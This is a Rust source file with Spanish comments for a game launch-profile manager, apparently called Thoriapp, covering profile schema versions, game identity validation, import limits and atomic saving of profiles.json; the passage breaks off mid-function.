use serde::{Deserialize, Serialize};
use std::fs;
use std::io::ErrorKind;
use std::path::{Path, PathBuf};
use std::sync::Mutex;

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Profile {
    pub id: String,
    pub name: String,
    pub appid: u32,
    pub game_name: String,
    pub enabled_params: Vec<bool>,
    pub selected_community_recs: Vec<usize>,
    pub selected_engine_recs: Vec<usize>,
    pub force_proton: bool,
    /// **Campo heredado.** Los modos experto/guiado ya no existen en la interfaz y la app
    /// ya no lo lee, pero sigue en el formato persistido para que los perfiles antiguos
    /// carguen y se re-guarden sin perder datos ni migrar nada (eso es la fase 4). Al
    /// guardar siempre va en `false`.
    pub expert_mode: bool,
    pub manual_command: Option<String>,
    pub use_manual_command: bool,
    pub notes: Option<String>,
    /// Comando **exacto** que el motor confirmó al guardar el perfil.
    ///
    /// Antes no se guardaba y el comando se reconstruía al leer, a partir de
    /// `enabled_params` y las recomendaciones. Eso daba otro texto: los argumentos que
    /// Thoriapp no conoce se perdían (no están en el catálogo, así que no había forma de
    /// reconstruirlos), y el orden podía cambiar. Es el fallo «guardo
    /// `PROTON_USE_NTSYNC=1 %command%` y en Perfiles sale otro comando».
    ///
    /// Es opcional para que los perfiles antiguos sigan cargando: si falta, se sigue usando
    /// la reconstrucción de siempre. Un perfil con `command` se muestra tal cual, sin
    /// reinterpretarlo.
    #[serde(default)]
    pub command: Option<String>,
    pub created_at: String,
    pub updated_at: String,
    #[serde(default)]
    pub order: u32,
    /// Versión del formato. Ausente en los archivos anteriores a este campo, que
    /// se tratan como versión 1 (su estructura es la misma).
    #[serde(default)]
    pub version: Option<u32>,
    /// Identidad **acreditada** del juego al que pertenece el perfil.
    ///
    /// Ausente en todos los perfiles históricos, y eso es información, no un hueco: un
    /// perfil sin este campo **no acredita** a qué juego pertenece. No se rellena por
    /// parecido de nombre ni por `appid` heredado; se queda como
    /// `IdentidadDeJuego::SinIdentidad` hasta que el usuario lo reasocie a mano.
    ///
    /// No guarda ninguna clave derivada (tipo `steam:440`): se calcula con
    /// [`IdentidadDeJuego::clave`] para que no pueda contradecir a los campos.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub identidad: Option<IdentidadDeJuego>,
}

impl Profile {
    /// Identidad efectiva del perfil. Un perfil histórico sin campo de identidad no
    /// acredita nada.
    pub fn identidad(&self) -> IdentidadDeJuego {
        self.identidad.clone().unwrap_or(IdentidadDeJuego::SinIdentidad)
    }

    /// Versión **efectiva** del formato del perfil.
    ///
    /// Un perfil sin `version` es de la versión 1, no de la actual: es un archivo antiguo.
    /// Distinguir esto es lo que impide que un perfil histórico se trate como si ya
    /// cumpliera el contrato nuevo.
    pub fn version_efectiva(&self) -> u32 {
        self.version.unwrap_or(PROFILE_SCHEMA_VERSION_V1)
    }

    /// Clave canónica del juego, si está acreditada.
    pub fn juego_id(&self) -> Option<String> {
        self.identidad().clave()
    }

    /// Comprueba que la versión declarada y la identidad no se contradicen.
    ///
    /// - v1: no puede llevar identidad (ese campo no existía, así que un v1 con identidad
    ///   es un archivo manipulado o mal convertido).
    /// - v2 en adelante: puede llevarla o no. Un perfil v2 sin identidad es legítimo
    ///   mientras no se haya reasociado; no se le inventa ninguna.
    ///
    /// No se usa para **subir** versiones: solo para rechazar combinaciones imposibles.
    pub fn validar_coherencia(&self) -> Result<(), String> {
        let v = self.version_efectiva();
        if !(PROFILE_SCHEMA_VERSION_V1..=PROFILE_SCHEMA_VERSION).contains(&v) {
            return Err(format!(
                "El perfil «{}» declara una versión {} que esta versión de Thoriapp no \
                 conoce (entiende de la {} a la {}). Actualiza la app.",
                self.name, v, PROFILE_SCHEMA_VERSION_V1, PROFILE_SCHEMA_VERSION
            ));
        }
        if v < PROFILE_SCHEMA_VERSION && self.identidad.is_some() {
            return Err(format!(
                "El perfil «{}» se declara de la versión {} pero trae identidad de juego, \
                 que no existía en esa versión. No se va a reinterpretar.",
                self.name, v
            ));
        }
        if let Some(i) = &self.identidad {
            i.validar()?;
        }
        // La identidad Steam y el `appid` del perfil tienen que decir lo mismo: si no, el
        // perfil pertenece a dos juegos según qué campo se mire.
        if let Some(IdentidadDeJuego::Steam { appid }) = &self.identidad {
            if *appid != self.appid {
                return Err(format!(
                    "El perfil «{}» dice ser del juego de Steam {} pero lleva el AppID {}. \
                     No se va a adivinar cuál es el bueno.",
                    self.name, appid, self.appid
                ));
            }
        }
        Ok(())
    }
}

/// Comprueba que un perfil importado es coherente antes de guardarlo.
///
/// La validación de `serde` solo garantiza que los tipos cuadran: un archivo
/// podía traer `name` de 4 MB o `enabled_params` con cien mil entradas y pasaba.
/// Devuelve `Err(motivo)` con el primer problema encontrado.
fn validate_imported_profile(profile: &Profile) -> Result<(), String> {
    // - Versión futura: se rechaza **antes** de cualquier reserialización, porque
    //   reinterpretarlo con este `serde` tiraría los campos que no conoce.
    // - v1 con identidad, identidad mal formada o AppID incoherente: también se rechaza,
    //   aquí igual que al leer la colección. La importación no es una puerta más laxa.
    profile.validar_coherencia()?;

    if profile.name.trim().is_empty() {
        return Err("Hay un perfil sin nombre y no se puede importar.".to_string());
    }
    if profile.name.chars().count() > MAX_PROFILE_TEXT {
        return Err(format!(
            "El nombre «{}…» es demasiado largo (máximo {} caracteres).",
            profile.name.chars().take(30).collect::<String>(),
            MAX_PROFILE_TEXT
        ));
    }
    if profile.game_name.chars().count() > MAX_PROFILE_TEXT {
        return Err(format!(
            "Un perfil tiene un nombre de juego demasiado largo (máximo {} caracteres).",
            MAX_PROFILE_TEXT
        ));
    }
    if let Some(notes) = profile.notes.as_ref() {
        if notes.chars().count() > MAX_PROFILE_NOTES {
            return Err(format!(
                "Las notas de «{}» son demasiado largas (máximo {} caracteres).",
                profile.name,
                MAX_PROFILE_NOTES
            ));
        }
    }

    // Las listas de selecciones son índices sobre las opciones del juego: un
    // índice fuera de rango reventaba al reconstruir el comando.
    let max_params = crate::rules::for_appid(profile.appid).params.len();
    for (label, len, limit) in [
        ("parámetros", profile.enabled_params.len(), max_params),
        (
            "recomendaciones de la comunidad",
            profile.selected_community_recs.len(),
            MAX_SELECTIONS,
        ),
        (
            "recomendaciones del motor",
            profile.selected_engine_recs.len(),
            MAX_SELECTIONS,
        ),
    ] {
        if len > limit {
            return Err(format!(
                "«{}» trae {} entradas en {}, pero como mucho puede tener {}.",
                profile.name, len, label, limit
            ));
        }
    }

    // Un índice de parámetro que no existe dejaría el perfil incoherente al
    // reconstruir su comando (el mismo appid puede tener menos opciones aquí).
    if let Some(bad) = profile.selected_community_recs.iter().find(|&&i| i >= MAX_SELECTIONS) {
        return Err(format!(
            "«{}» selecciona la recomendación {} y no existe.",
            profile.name, bad
        ));
    }
    if let Some(bad) = profile.selected_engine_recs.iter().find(|&&i| i >= MAX_SELECTIONS) {
        return Err(format!(
            "«{}» selecciona la recomendación de motor {} y no existe.",
            profile.name, bad
        ));
    }

    Ok(())
}

/// Versión de la **colección** en disco (`profiles.json`).
///
/// Es distinta de `PROFILE_SCHEMA_VERSION`, que numera cada perfil por separado: una
/// colección puede contener perfiles de varias versiones y eso es legítimo.
///
/// La colección v2 **cambia el nombre de la clave** de `profiles` a `perfiles`. No es
/// cosmética: es la única forma de que una build anterior (que solo conoce `profiles`)
/// falle en la deserialización en vez de leer los perfiles que entiende e ignorar en
/// silencio los campos nuevos. Con `profiles`, la build vieja cargaba, editaba y
/// reescribía el fichero **perdiendo la identidad** de los perfiles (comprobado: el
/// campo añadido desaparece de la salida). Con `perfiles`, el `serde` da error, la
/// lectura estricta aborta y ninguna ruta mutadora escribe.
///
/// La colección **v1** (`{"profiles":[...]}`) se sigue leyendo, y solo se convierte
/// cuando una mutación explícita del usuario lo justifica.
pub const COLECCION_SCHEMA_VERSION: u32 = 2;

/// Marca de la colección v2. Permite distinguirla de un fichero corrupto por su forma
/// en vez de por un error de deserialización genérico.
pub const COLECCION_FORMATO: &str = "thoriapp.perfiles";

/// Nombre de la copia que se deja antes de convertir una colección v1 a v2.
const COPIA_PREVIA_V1: &str = "profiles.json.v1.bak";

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ProfilesData {
    /// Se lee y se escribe con la clave **`perfiles`** (formato v2).
    ///
    /// El nombre de campo sigue siendo `profiles` en Rust para no renombrar todo el módulo;
    /// lo que cambia en disco es la clave, y ese cambio es el que protege frente a una build
    /// anterior. `alias = "profiles"` permite que `serde` acepte también la clave v1: la
    /// decisión de convertir o no la toma `interpretar_coleccion` con `EstadoColeccion`, no
    /// `serde`. Sin ese alias, leer un fichero v1 fallaría.
    #[serde(rename = "perfiles", alias = "profiles")]
    pub profiles: Vec<Profile>,
}

// ==================== DTO PARA IPC ====================

/// Perfil tal como lo ve el frontend: los datos **persistidos** más los **derivados**.
///
/// `juego_id` no es un campo del perfil porque no se guarda: se calcula desde
/// `identidad`. Mantenerlo fuera evita que un valor derivado pueda persistirse y
/// quedar desincronizado con los campos que lo originan. `#[serde(skip_serializing)]`
/// en el propio `Profile` no bastaría: saltarse la serialización y no tener el campo son
/// cosas distintas, y el perfil se serializa también al exportar a disco.
#[derive(Debug, Clone, Serialize)]
pub struct PerfilParaUi {
    pub perfil: Profile,
    /// Clave canónica del juego, ya calculada por Rust. `None` = sin identidad acreditada.
    pub juego_id: Option<String>,
    /// `true` si el id del perfil se repite en la colección y por tanto no se puede
    /// actualizar, borrar ni exportar por separado sin ambigüedad.
    pub id_ambiguo: bool,
}


/// Versión del formato de **perfil** que escribe esta build.
///
/// Un perfil v2 es el que puede llevar `identidad` acreditada. Los perfiles históricos
/// sin `version` son v1 y **se quedan** en v1: no se suben al leerlos, porque subir la
/// versión de un perfil que nadie ha vuelto a guardar afirmaría que cumple un contrato que
/// no cumple (no tiene identidad, y no la va a tener sin una decisión del usuario).
pub const PROFILE_SCHEMA_VERSION_V1: u32 = 1;
/// Versión de perfil que introduce el contrato de identidad.
pub const PROFILE_SCHEMA_VERSION: u32 = 2;

/// Lanzadores admitidos como **espacio de identidad** y sus orígenes válidos.
///
/// No es una lista de lanzadores soportados por la app: es la lista cerrada de lo que se
/// acepta como identidad acreditada. Un lanzador que no esté aquí puede seguir teniendo
/// juegos en la biblioteca; lo que no puede es acreditar un perfil por su cuenta.
///
/// `("heroic", Some(espacios))`: `espacio` es obligatorio y debe ser uno de los indicados,
/// porque Heroic agrupa varias tiendas y sus ids **no comparten espacio**.
const ESPACIOS_DE_IDENTIDAD: &[(&str, Option<&[&str]>)] = &[
    // Heroic: el id de un sideload (`epic-123`) no puede confundirse con el de la Epic
    // Store (`epic-123`), así que la tienda forma parte de la identidad.
    ("heroic", Some(&["epic", "gog", "amazon", "sideload"])),
    // Lutris y Heronite tienen un único espacio de ids propio.
    ("lutris", None),
    ("heronite", None),
];

/// ¿Es `lanzador` un lanzador admitido para acreditar identidad?
fn lanzador_de_identidad_admitido(lanzador: &str) -> bool {
    ESPACIOS_DE_IDENTIDAD.iter().any(|(l, _)| *l == lanzador)
}

/// ¿Es `espacio` un origen válido para ese lanzador?
///
/// Devuelve `Ok` si el espacio es correcto para el lanzador (incluido «ninguno» para los
/// lanzadores de espacio único, que no deben declararlo).
fn validar_espacio_de_identidad(lanzador: &str, espacio: Option<&str>) -> Result<(), String> {
    let (_, espacios) = ESPACIOS_DE_IDENTIDAD
        .iter()
        .find(|(l, _)| *l == lanzador)
        .ok_or_else(|| {
            format!(
                "«{}» no es un lanzador del que se pueda acreditar identidad.",
                lanzador
            )
        })?;

    match espacios {
        Some(permitidos) => match espacio {
            Some(e) if permitidos.contains(&e) => Ok(()),
            Some(e) => Err(format!(
                "«{}» no es un origen válido de {} (válidos: {}).",
                e,
                lanzador,
                permitidos.join(", ")
            )),
            None => Err(format!(
                "Falta el origen de {}: sin él no se puede distinguir de qué tienda es. \
                 Válidos: {}.",
                lanzador,
                permitidos.join(", ")
            )),
        },
        // Lanzador de espacio único: declarar uno sería inventarse una separación que no
        // existe, y permitiría colar el mismo id dos veces con espacios distintos.
        None => match espacio {
            None => Ok(()),
            Some(e) => Err(format!(
                "{} tiene un único espacio de identificadores y no admite el origen «{}».",
                lanzador, e
            )),
        },
    }
}

/// Identidad **acreditada** de un juego. La decide Rust, nunca el frontend.
///
/// Tres casos y ni uno más. Lo que **no** es identidad aquí:
/// - el **nombre** del juego (cambia, se repite, lo escribe el usuario);
/// - la **ruta** de instalación (se mueve, se reinstala);
/// - un **hash** del nombre (es el nombre con otra forma);
/// - un **AppID inventado** para un juego que no está en Steam.
///
/// Que una identidad sea **válida** (pasa [`IdentidadDeJuego::validar`]) no significa que
/// el juego exista: valida la forma, no la procedencia real. Comprobarla es cosa de la
/// integración con la biblioteca de Rust.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "tipo", rename_all = "snake_case")]
pub enum IdentidadDeJuego {
    /// Juego de Steam. Aquí el AppID **sí** es identidad: lo asigna Valve y es estable.
    /// El AppID 0 no es un juego de Steam: es el hueco de «no es de Steam».
    Steam { appid: u32 },
    /// Juego de otro lanzador con identificador propio no vacío.
    ///
    /// `espacio` desambigua dentro del lanzador cuando este agrupa varias tiendas
    /// (Heroic: `epic`, `gog`, `amazon`, `sideload`). Sin él, un sideload llamado
    /// `epic-123` y el `epic-123` de la Epic Store serían el mismo juego.
    Externo {
        lanzador: String,
        #[serde(default, skip_serializing_if = "Option::is_none")]
        espacio: Option<String>,
        id: String,
    },
    /// No hay identidad acreditada, y se dice explícitamente.
    ///
    /// Un perfil así se conserva, se lista y se exporta, pero **no se puede cargar**
    /// ni asociar a un juego sin una reasociación manual del usuario.
    SinIdentidad,
}

/// Construye la identidad de un juego de la **biblioteca** a partir de lo que devuelven
/// los lanzadores. Es la única puerta: `launchers.rs` no decide claves por su cuenta.
///
/// La regla es la misma que la de un perfil, y por eso se reutiliza `IdentidadDeJuego`:
///
/// - Un juego de Steam con AppID real es `Steam { appid }`.
/// - Un juego de Lutris/Heronite lo es por su `id_de_lanzador`.
/// - Un juego de Heroic lo es por `(origen_tienda, id_de_lanzador)`, porque sus tiendas no
///   comparten espacio de ids.
///
/// Un `appid` técnico de un juego externo **no** lo convierte en Steam: un juego de Lutris
/// puede traer el AppID de su versión de Steam para la carátula, y sigue siendo de Lutris.
///
/// Devuelve `SinIdentidad` cuando no hay nada que acredite el juego (sin `id_de_lanzador`,
/// en blanco, o un lanzador que no admite identidad). No se inventa una identidad.
pub fn identidad_de_juego_de_biblioteca(
    lanzador: &str,
    appid: Option<u32>,
    id_de_lanzador: Option<&str>,
    origen_tienda: Option<&str>,
) -> IdentidadDeJuego {
    // Steam: la identidad es el AppID real. El 0 no identifica nada en Steam.
    if lanzador == "steam" {
        return match appid {
            Some(a) if a != 0 => IdentidadDeJuego::Steam { appid: a },
            _ => IdentidadDeJuego::SinIdentidad,
        };
    }

    // El resto: identidad por el id del lanzador. Un id en blanco no acredita nada.
    let id = match id_de_lanzador.map(str::trim) {
        Some(i) if !i.is_empty() => i,
        _ => return IdentidadDeJuego::SinIdentidad,
    };
    let identidad = IdentidadDeJuego::Externo {
        lanzador: lanzador.to_string(),
        espacio: origen_tienda.map(str::to_string),
        id: id.to_string(),
    };
    // Se valida con el mismo contrato que los perfiles: si el lanzador o el espacio no son
    // admitidos, el juego se queda sin identidad en lugar de producir una clave inventada.
    if identidad.validar().is_ok() {
        identidad
    } else {
        IdentidadDeJuego::SinIdentidad
    }
}

impl IdentidadDeJuego {
    /// Comprueba que la identidad tiene forma válida y está normalizada.
    ///
    /// Es la puerta única para lo que entra por importación o por IPC. **No** dice si el
    /// juego existe: solo que la identidad puede representar algo.
    pub fn validar(&self) -> Result<(), String> {
        match self {
            IdentidadDeJuego::Steam { appid } => {
                if *appid == 0 {
                    return Err(
                        "El AppID 0 no identifica un juego de Steam: es el valor que se usa                          para «este juego no es de Steam»."
                            .to_string(),
                    );
                }
                Ok(())
            }
            IdentidadDeJuego::Externo {
                lanzador,
                espacio,
                id,
            } => {
                let lanzador_norm = lanzador.trim().to_lowercase();
                if lanzador_norm.is_empty() {
                    return Err("Una identidad externa necesita un lanzador.".to_string());
                }
                if lanzador_norm != *lanzador {
                    return Err(format!(
                        "El lanzador «{}» no está en la forma esperada («{}»).",
                        lanzador, lanzador_norm
                    ));
                }
                if lanzador_norm == "steam" {
                    return Err(
                        "«steam» no es un lanzador externo: un juego de Steam se identifica \
                         por su AppID, no por un id de texto."
                            .to_string(),
                    );
                }
                if id.trim().is_empty() {
                    return Err(
                        "Una identidad externa necesita un identificador y este está vacío."
                            .to_string(),
                    );
                }
                if id.trim() != id {
                    return Err(format!(
                        "El identificador «{}» lleva espacios en blanco alrededor.",
                        id
                    ));
                }
                if !lanzador_de_identidad_admitido(&lanzador_norm) {
                    return Err(format!(
                        "«{}» no es un lanzador del que se pueda acreditar identidad.",
                        lanzador_norm
                    ));
                }
                validar_espacio_de_identidad(&lanzador_norm, espacio.as_deref())
            }
            // La ausencia de identidad es un estado explícito y válido; lo que no puede es
            // usarse para acreditar nada (ver `acredita`).
            IdentidadDeJuego::SinIdentidad => Ok(()),
        }
    }

    /// Clave canónica para el frontend, o `None` si no hay identidad acreditada.
    ///
    /// **Solo se calcula para identidades válidas**: una identidad mal formada no tiene
    /// clave, de modo que no puede colarse en el agrupado por parecer un texto plausible
    /// (por ejemplo un `Steam { appid: 0 }`, que daría `steam:0`).
    ///
    /// La forma es inequívoca porque separa los componentes con `:` **y** porque los
    /// campos no admiten `:` libremente: `espacio` está en una lista cerrada y `lanzador`
    /// también, así que `heroic` + `epic` + `123` no puede dar lo mismo que otro juego.
    /// Aun así, la comparación real no usa esta cadena: usa [`IdentidadDeJuego::acredita`], que
    /// compara campo a campo.
    pub fn clave(&self) -> Option<String> {
        self.validar().ok()?;
        match self {
            IdentidadDeJuego::Steam { appid } => Some(format!("steam:{}", appid)),
            IdentidadDeJuego::Externo {
                lanzador,
                espacio,
                id,
            } => match espacio {
                Some(e) => Some(format!("{}:{}:{}", lanzador, e, id)),
                None => Some(format!("{}:{}", lanzador, id)),
            },
            IdentidadDeJuego::SinIdentidad => None,
        }
    }

    /// ¿Acredita esta identidad un juego concreto? Es la **única** comprobación que decide
    /// si un perfil pertenece a un juego.
    ///
    /// Compara la estructura, no la clave derivada: dos identidades solo acreditan si
    /// ambas son válidas y coinciden campo a campo. Así ninguna concatenación puede hacer
    /// que dos juegos distintos compartan identidad.
    pub fn acredita(&self, otra: &IdentidadDeJuego) -> bool {
        if self.validar().is_err() || otra.validar().is_err() {
            return false;
        }
        match (self, otra) {
            (IdentidadDeJuego::Steam { appid: a }, IdentidadDeJuego::Steam { appid: b }) => a == b,
            (
                IdentidadDeJuego::Externo {
                    lanzador: l1,
                    espacio: e1,
                    id: i1,
                },
                IdentidadDeJuego::Externo {
                    lanzador: l2,
                    espacio: e2,
                    id: i2,
                },
            ) => l1 == l2 && e1 == e2 && i1 == i2,
            // Sin identidad no se acredita nada, ni siquiera contra otra ausencia: dos
            // perfiles sin identidad no son «el mismo juego».
            _ => false,
        }
    }
}

/// Carpeta de configuración de perfiles. **Solo en pruebas** se puede redirigir.
///
/// Sin esta costura, los tests escribirían en el `profiles.json` real del usuario: el
/// `dirs::config_dir()` de cada test apuntaría al mismo sitio. Es `#[cfg(test)]` para que
/// en producción no exista siquiera la posibilidad de cambiarla.
#[cfg(test)]
static DIR_DE_PRUEBAS: Mutex<Option<PathBuf>> = Mutex::new(None);

#[cfg(test)]
fn fijar_dir_de_pruebas(dir: Option<PathBuf>) {
    *DIR_DE_PRUEBAS.lock().unwrap_or_else(|e| e.into_inner()) = dir;
}

/// Resuelve la carpeta de perfiles **sin tocar el disco**.
///
/// Resolver la ruta y crearla son cosas distintas: antes esta función hacía
/// `create_dir_all`, y como la llamaba toda lectura (incluida la simple consulta de la
/// lista o una exportación), mirar los perfiles creaba la carpeta en el `config_dir` del
/// usuario. Una lectura no debe tener efectos secundarios.
fn resolver_dir_de_perfiles() -> PathBuf {
    #[cfg(test)]
    {
        // Se copia el valor y se suelta el cerrojo antes de tocar el disco: si no, un test
        // que llame a esta función con el cerrojo tomado se bloquearía a sí mismo.
        let forzado = DIR_DE_PRUEBAS
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .clone();
        if let Some(dir) = forzado {
            return dir;
        }
    }

    dirs::config_dir()
        .unwrap_or_else(|| PathBuf::from("."))
        .join("thoriapp")
        .join("profiles")
}

fn get_profiles_file() -> PathBuf {
    resolver_dir_de_perfiles().join("profiles.json")
}

/// Crea la carpeta de perfiles si no existe. Solo para la ruta que va a **escribir**.
fn asegurar_dir_de_perfiles() -> Result<PathBuf, String> {
    let dir = resolver_dir_de_perfiles();
    if !dir.is_dir() {
        fs::create_dir_all(&dir).map_err(|e| {
            format!(
                "No se pudo crear la carpeta de perfiles ({}): {}",
                dir.display(),
                e
            )
        })?;
    }
    Ok(dir)
}

/// Tamaño máximo de un archivo de perfiles a importar (un perfil ocupa ~1 KB).
const MAX_IMPORT_BYTES: u64 = 5 * 1024 * 1024;
const DEFAULT_EXPORT_NAME: &str = "thoriapp_perfiles_backup.json";

/// Tope de perfiles por importación. 5 MB dan para decenas de miles de perfiles
/// mínimos; ninguno real se acerca, y sin tope un archivo así bloquea la UI.
const MAX_IMPORTED_PROFILES: usize = 500;

/// Tope de longitud para los textos libres de un perfil. Con 5 MB de archivo, un
/// `name` de 4 MB pasaba la validación de tamaño global y se guardaba entero.
const MAX_PROFILE_TEXT: usize = 200;
const MAX_PROFILE_NOTES: usize = 4000;

/// Tope de índices por lista de selecciones. Ningún juego pasa de ~10 parámetros.
const MAX_SELECTIONS: usize = 64;

/// Ejecutables que Thoriapp acepta como primera palabra de un comando manual.
///
/// Ya no es una lista propia: es la del motor, para que solo haya una. Antes había tres
/// copias (esta, `launch_command::LANZADORES_PERMITIDOS` y `ALLOWED_COMMANDS` en
/// `src/lib/command.ts`) y bastaba con tocar una para que la app se contradijera consigo
/// misma. La de TS se queda porque el frontend avisa mientras se escribe, pero su test
/// comprueba que coincide con la de Rust.
#[cfg_attr(not(test), allow(dead_code))]
const ALLOWED_MANUAL_COMMANDS: &[&str] = &crate::launch_command::LANZADORES_PERMITIDOS;

/// Longitud máxima de un comando manual.
///
/// Se mantiene igual que `launch_command::MAX_LONGITUD`; el test
/// `la_longitud_maxima_coincide_con_el_motor` impide que se separen.
/// Longitud máxima de un comando manual.
#[cfg_attr(not(test), allow(dead_code))]
const MAX_MANUAL_COMMAND_LENGTH: usize = 2000;

/// ¿Es seguro este comando manual? Devuelve `Err(motivo)` si no lo es.
///
/// Un `manual_command` puede venir de un perfil importado, es decir, de un archivo
/// que el usuario abrió sin saber qué contiene. No se ejecuta nunca desde la app
/// (Steam lo interpreta), pero sí se copia y se pega tal cual en Steam, así que hay
/// que impedir que un archivo ajeno deje aquí una orden encadenada.
///
/// Misma lista cerrada que `checkManualCommand` del frontend, por duplicado y sin
/// dependencias: esto tiene que ser barato y obvio al leerlo.
fn check_manual_command(command: &str) -> Result<(), String> {
    // Delegado en el motor único. Antes había aquí una segunda implementación de las mismas
    // reglas (lista de lanzadores, caracteres prohibidos, marcador, rutas), y dos
    // validadores que dicen lo mismo acaban diciendo cosas distintas.
    //
    // Lo que este puente NO cambia:
    //  - el formato del perfil ni la versión del esquema;
    //  - el texto de los mensajes de la mayoría de casos, porque salen del mismo sitio;
    //  - los perfiles ya guardados.
    //
    // Lo que sí cambia, y está cubierto por los tests de caracterización de abajo:
    //
    //  1. `env FOO=1 mangohud %command%` ahora se ACEPTA. El validador viejo partía por
    //     espacios y tomaba `env` como el programa, que no estaba en su lista. `env` es un
    //     lanzador legítimo (está en `LANZADORES_PERMITIDOS`) y el motor nuevo lo entiende
    //     como envoltorio, así que rechazarlo dejaba fuera comandos válidos que Steam
    //     acepta.
    //  2. `FOO="a b" %command%` ahora se ACEPTA. El validador viejo partía por espacios
    //     ciegos y veía tres tokens donde hay dos. El motor tokeniza de verdad.
    //  3. Una comilla sin cerrar ahora se RECHAZA con código `sintaxis`. Antes pasaba. Es
    //     intencionado: la línea se puede conservar e importar, pero no presentar como
    //     válida para lanzar.
    //
    // Nada de esto afecta a un perfil guardado que ya estuviera cargado: lo que se valida
    // es el comando al guardarlo, y los que ya estaban guardados no se revalidan.
    crate::launch_command::validar(command).map_err(|m| m.mensaje)
}

/// Convierte lo que escribe el usuario en una ruta real: quita espacios y comillas,
/// acepta `file://` (al arrastrar un archivo) y expande `~` a la carpeta personal.
fn expand_path(raw: &str) -> PathBuf {
    let mut s = raw.trim();

    if s.len() >= 2 {
        let b = s.as_bytes();
        let first = b[0];
        let last = b[s.len() - 1];
        if (first == b'"' && last == b'"') || (first == b'\'' && last == b'\'') {
            s = &s[1..s.len() - 1];
        }
    }

    if let Some(rest) = s.strip_prefix("file://") {
        s = rest;
    }

    if s == "~" {
        return dirs::home_dir().unwrap_or_else(|| PathBuf::from("."));
    }
    if let Some(rest) = s.strip_prefix("~/") {
        if let Some(home) = dirs::home_dir() {
            return home.join(rest);
        }
    }

    PathBuf::from(s)
}

/// Un usuario normal no puede escribir directamente en `/home/` (solo en `/home/<su_usuario>/`).
/// Si la ruta es un archivo colgando de `/home/`, se usa la carpeta personal en su lugar.
fn redirect_from_home_root(path: PathBuf) -> PathBuf {
    if path.extension().is_some() && path.parent() == Some(Path::new("/home")) {
        if let (Some(name), Some(home)) = (path.file_name(), dirs::home_dir()) {
            return home.join(name);
        }
    }
    path
}

/// Nombre de archivo seguro a partir de un texto cualquiera.
fn sanitize_filename(name: &str) -> String {
    let cleaned: String = name
        .chars()
        .map(|c| if c.is_alphanumeric() || c == '-' || c == '_' { c } else { '_' })
        .collect();
    let trimmed = cleaned.trim_matches('_');
    if trimmed.is_empty() {
        "perfil".to_string()
    } else {
        trimmed.to_string()
    }
}

/// Mensaje de error de archivo comprensible para el usuario.
fn io_error_message(action: &str, path: &Path, e: &std::io::Error) -> String {
    match e.kind() {
        ErrorKind::NotFound => format!("{}: no existe «{}»", action, path.display()),
        ErrorKind::PermissionDenied => format!(
            "{}: sin permiso para «{}». Prueba con una ruta dentro de tu carpeta personal (por ejemplo ~/Descargas).",
            action,
            path.display()
        ),
        _ => format!("{}: {} ({})", action, e, path.display()),
    }
}

/// Escritura atómica: se escribe un archivo temporal y se renombra, así un corte a mitad
/// de guardado no deja el archivo real a medias.
fn write_atomic(path: &Path, content: &str) -> std::io::Result<()> {
    let mut tmp_name = path
        .file_name()
        .map(|n| n.to_os_string())
        .unwrap_or_default();
    tmp_name.push(".tmp");
    let tmp = path.with_file_name(tmp_name);

    fs::write(&tmp, content)?;
    if let Err(e) = fs::rename(&tmp, path) {
        let _ = fs::remove_file(&tmp);
        return Err(e);
    }
    Ok(())
}

/// Resultado de leer la colección, con la distinción que importa.
///
/// Antes, «no hay fichero», «el fichero está vacío» y «no se pudo leer» acababan los tres
/// en una colección con cero perfiles. Eso no es un detalle: la UI decía «no tienes
/// perfiles» y la exportación decía «No hay perfiles para exportar» cuando en realidad el
/// fichero existía y estaba lleno. Ahora cada caso se nombra.
#[derive(Debug, Clone, PartialEq)]
pub enum EstadoColeccion {
    /// No hay fichero todavía: es la primera vez que se abre la app.
    Ausente,
    /// Hay fichero, se ha leído bien y **no tiene ningún perfil**.
    VaciaV2,
    /// Hay fichero en formato v1 y se ha leído bien. Se convertirá en la próxima mutación.
    V1,
    /// Hay fichero en formato v2 y se ha leído bien.
    V2,
}

/// Colección leída del disco.
#[derive(Debug, Clone)]
pub struct ColeccionLeida {
    pub data: ProfilesData,
    pub estado: EstadoColeccion,
    /// Bytes exactos del fichero, para la copia previa a convertir y para devolver el
    /// original intacto si algo sale mal.
    pub crudo: Option<String>,
}

impl ColeccionLeida {
    fn nueva_ausente() -> Self {
        ColeccionLeida {
            data: ProfilesData {
                profiles: Vec::new(),
            },
            estado: EstadoColeccion::Ausente,
            crudo: None,
        }
    }

}

/// Comprueba la versión de la colección declarada en un fichero v2.
fn validar_version_coleccion(v: u32) -> Result<(), String> {
    if v > COLECCION_SCHEMA_VERSION {
        return Err(format!(
            "Tus perfiles los ha guardado una versión más nueva de Thoriapp (colección {}; \
             esta entiende hasta la {}). Actualiza la app. \
             No se va a escribir encima para no perder datos.",
            v, COLECCION_SCHEMA_VERSION
        ));
    }
    if v < 2 {
        return Err(format!(
            "El archivo de perfiles declara una colección {} con el formato nuevo. \
             Eso es contradictorio y no se va a tocarlo.",
            v
        ));
    }
    Ok(())
}

/// Interpreta el texto de `profiles.json`, sea v1 o v2.
///
/// **No escribe nada.** La conversión v1→v2 ocurre solo en una mutación explícita, no aquí.
fn interpretar_coleccion(content: &str) -> Result<ColeccionLeida, String> {
    let value: serde_json::Value = serde_json::from_str(content).map_err(|e| {
        format!("El archivo de perfiles no es un JSON válido ({}).", e)
    })?;

    let obj = value.as_object().ok_or_else(|| {
        "El archivo de perfiles no tiene el formato de Thoriapp (se esperaba un objeto)."
            .to_string()
    })?;

    // Una colección que se declara v2 con la clave `profiles` es contradictoria: no se
    // interpreta como lo que diga su versión, se rechaza.
    if obj.contains_key("profiles") && obj.contains_key("version_coleccion") {
        return Err(
            "El archivo de perfiles declara una versión de colección pero usa la clave \
             antigua `profiles`. Eso es contradictorio y no se va a tocarlo."
                .to_string(),
        );
    }

    // F18: la clave antigua `profiles` solo vale para las variantes históricas acreditadas,
    // que **no declaraban** `formato`. Si el fichero trae la clave antigua y además un
    // marcador `formato`, o es de otro producto o es una mezcla que no se sabe interpretar;
    // en ambos casos se rechaza, porque leerlo como v1 descartaría lo que ese marcador
    // pretendía decir.
    if obj.contains_key("profiles") {
        if let Some(formato) = obj.get("formato") {
            let descrito = match formato.as_str() {
                Some(f) if f == COLECCION_FORMATO => {
